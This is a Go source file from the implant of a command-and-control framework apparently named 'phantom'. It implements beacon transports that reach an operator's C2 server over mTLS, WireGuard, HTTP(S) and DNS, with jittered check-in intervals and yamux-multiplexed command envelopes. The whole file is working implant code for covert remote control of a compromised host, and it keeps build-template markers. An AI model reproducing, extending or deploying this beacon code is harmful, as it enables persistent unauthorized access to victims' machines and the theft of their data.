package transports



import (
	"io"

	"log"


	"net/url"
	"time"

	"crypto/tls"

	"github.com/cryptdefender3232/phantom/implant/phantom/transports/mtls"


	"errors"

	"github.com/hashicorp/yamux"


	"github.com/cryptdefender3232/phantom/implant/phantom/transports/httpclient"

	"net"

	"github.com/cryptdefender3232/phantom/implant/phantom/transports/wireguard"
	"golang.zx2c4.com/wireguard/device"


	"strconv"


	"github.com/cryptdefender3232/phantom/implant/phantom/transports/dnsclient"

	"github.com/cryptdefender3232/phantom/implant/phantom/util"
	pb "github.com/cryptdefender3232/phantom/protobuf/phantompb"
)

var (
	_ url.URL
	_ io.Writer
)

type BeaconInit func() error
type BeaconStart func() error
type BeaconRecv func() (*pb.Envelope, error)
type BeaconSend func(*pb.Envelope) error
type BeaconClose func() error
type BeaconCleanup func() error

type Beacon struct {
	Init    BeaconInit
	Start   BeaconStart
	Send    BeaconSend
	Recv    BeaconRecv
	Close   BeaconClose
	Cleanup BeaconCleanup

	ActiveC2 string
	ProxyURL string
}

func (b *Beacon) Interval() int64 {
	return GetInterval()
}

func (b *Beacon) Jitter() int64 {
	return GetJitter()
}

func (b *Beacon) Duration() time.Duration {
	log.Printf("Interval: %v Jitter: %v", b.Interval(), b.Jitter())
	jitterDuration := time.Duration(0)
	if 0 < b.Jitter() {
		jitterDuration = time.Duration(util.Int63n(b.Jitter()))
	}
	duration := time.Duration(b.Interval()) + jitterDuration
	log.Printf("Duration: %v", duration)
	return duration
}

func StartBeaconLoop(abort <-chan struct{}) <-chan *Beacon {
	log.Printf("Starting beacon loop ...")

	var beacon *Beacon
	nextBeacon := make(chan *Beacon)

	innerAbort := make(chan struct{})
	c2Generator := C2Generator(innerAbort)

	go func() {
		defer close(nextBeacon)
		defer func() {
			innerAbort <- struct{}{}
		}()

		log.Printf("Recv from c2 generator ...")
		for uri := range c2Generator {
			log.Printf("Next CC = %s", uri.String())

			switch uri.Scheme {

			case "mtls":
				beacon = mtlsBeacon(uri)
			case "wg":
				beacon = wgBeacon(uri)
			case "https":
				fallthrough
			case "http":
				beacon = httpBeacon(uri)

			case "dns":
				beacon = dnsBeacon(uri)

			default:
				log.Printf("Unknown c2 protocol %s", uri.Scheme)
			}
			select {
			case nextBeacon <- beacon:
			case <-abort:
				return
			}
		}
	}()

	return nextBeacon
}

func mtlsBeacon(uri *url.URL) *Beacon {
	log.Printf("Beacon -> %s", uri.String())
	var err error
	lport, err := strconv.Atoi(uri.Port())
	if err != nil {
		lport = 8888
	}

	var conn *tls.Conn
	var muxSession *yamux.Session
	beacon := &Beacon{
		ActiveC2: uri.String(),
		Init: func() error {
			return nil
		},
		Start: func() error {
			conn, err = mtls.MtlsConnect(uri.Hostname(), uint16(lport))
			if err != nil {
				return err
			}
			if conn == nil {
				return errors.New("[mtls] connect returned nil conn")
			}
			if _, err := conn.Write([]byte(mtls.YamuxPreface)); err != nil {
				_ = conn.Close()
				return err
			}
			cfg := yamux.DefaultConfig()
			cfg.Logger = log.Default()
			cfg.LogOutput = nil
			cfg.Logger = nil
			cfg.LogOutput = io.Discard
			muxSession, err = yamux.Client(conn, cfg)
			if err != nil {
				_ = conn.Close()
				return err
			}
			if muxSession == nil {
				_ = conn.Close()
				return errors.New("[mtls] failed to create yamux session (nil)")
			}
			return nil
		},
		Recv: func() (*pb.Envelope, error) {
			if muxSession == nil {
				return nil, errors.New("[mtls] recv called with nil yamux session")
			}
			stream, err := muxSession.Accept()
			if err != nil {
				return nil, err
			}
			if isNilInterface(stream) {
				return nil, errors.New("[mtls] accept returned nil stream")
			}
			defer stream.Close()
			return mtls.ReadEnvelope(stream)
		},
		Send: func(envelope *pb.Envelope) error {
			if envelope == nil {
				return errors.New("[mtls] nil envelope")
			}
			if muxSession == nil {
				return errors.New("[mtls] send called with nil yamux session")
			}
			stream, err := muxSession.Open()
			if err != nil {
				return err
			}
			if isNilInterface(stream) {
				return errors.New("[mtls] open returned nil stream")
			}
			defer stream.Close()
			return mtls.WriteEnvelope(stream, envelope)
		},
		Close: func() error {
			if muxSession != nil {
				_ = muxSession.Close()
				muxSession = nil
			}
			if conn != nil {
				err = conn.Close()
				if err != nil {
					return err
				}
				conn = nil
			}
			return nil
		},
		Cleanup: func() error {
			return nil
		},
	}

	return beacon
}


func wgBeacon(uri *url.URL) *Beacon {
	log.Printf("Establishing Beacon -> %s", uri.String())
	lport, err := strconv.Atoi(uri.Port())
	if err != nil {
		lport = 53
	}

	var conn net.Conn
	var dev *device.Device
	var muxSession *yamux.Session
	beacon := &Beacon{
		ActiveC2: uri.String(),
		Init: func() error {
			return nil
		},
		Start: func() error {
			addrs, err := net.LookupHost(uri.Hostname())
			if err != nil {
				return err
			}
			if len(addrs) == 0 {
				return errors.New("{{if .Config.Debug}}Invalid address{{end}}")
			}
			hostname := addrs[0]
			conn, dev, err = wireguard.WGConnect(hostname, uint16(lport))
			if err != nil {
				return err
			}
			if _, err := conn.Write([]byte(wireguard.YamuxPreface)); err != nil {
				_ = conn.Close()
				_ = dev.Down()
				return err
			}
			cfg := yamux.DefaultConfig()
			cfg.Logger = log.Default()
			cfg.LogOutput = nil
			cfg.Logger = nil
			cfg.LogOutput = io.Discard
			muxSession, err = yamux.Client(conn, cfg)
			if err != nil {
				_ = conn.Close()
				_ = dev.Down()
				return err
			}
			return nil
		},
		Recv: func() (*pb.Envelope, error) {
			stream, err := muxSession.Accept()
			if err != nil {
				return nil, err
			}
			defer stream.Close()
			return wireguard.ReadEnvelope(stream)
		},
		Send: func(envelope *pb.Envelope) error {
			stream, err := muxSession.Open()
			if err != nil {
				return err
			}
			defer stream.Close()
			return wireguard.WriteEnvelope(stream, envelope)
		},
		Close: func() error {
			if muxSession != nil {
				_ = muxSession.Close()
				muxSession = nil
			}
			if conn != nil {
				_ = conn.Close()
				conn = nil
			}
			if dev != nil {
				_ = dev.Down()
				dev = nil
			}
			return nil
		},
		Cleanup: func() error {
			return nil
		},
	}
	return beacon
}


func httpBeacon(uri *url.URL) *Beacon {

	log.Printf("Beaconing -> %s", uri)

	var client *httpclient.PhantomHTTPClient
	var err error
	opts := httpclient.ParseHTTPOptions(uri)
	beacon := &Beacon{
		ActiveC2: uri.String(),
		ProxyURL: opts.ProxyConfig,
		Init: func() error {
			client, err = httpclient.HTTPStartSession(uri.Host, uri.Path, opts)
			if err != nil {
				log.Printf("[beacon] http(s) connection error %s", err)
				return err
			}
			return nil
		},
		Start: func() error {
			return nil
		},
		Recv: func() (*pb.Envelope, error) {
			return client.ReadEnvelope()
		},
		Send: func(envelope *pb.Envelope) error {
			return client.WriteEnvelope(envelope)
		},
		Close: func() error {
			return nil
		},
		Cleanup: func() error {
			return client.CloseSession()
		},
	}

	return beacon
}


func dnsBeacon(uri *url.URL) *Beacon {
	var client *dnsclient.PhantomDNSClient
	var err error
	beacon := &Beacon{
		ActiveC2: uri.String(),
		Init: func() error {
			opts := dnsclient.ParseDNSOptions(uri)
			client, err = dnsclient.DNSStartSession(uri.Hostname(), opts)
			if err != nil {
				log.Printf("[beacon] dns connection error %s", err)
				return err
			}
			return nil
		},
		Start: func() error {
			return nil
		},
		Recv: func() (*pb.Envelope, error) {
			return client.ReadEnvelope()
		},
		Send: func(envelope *pb.Envelope) error {
			return client.WriteEnvelope(envelope)
		},
		Close: func() error {
			return nil
		},
		Cleanup: func() error {
			return client.CloseSession()
		},
	}
	return beacon
}


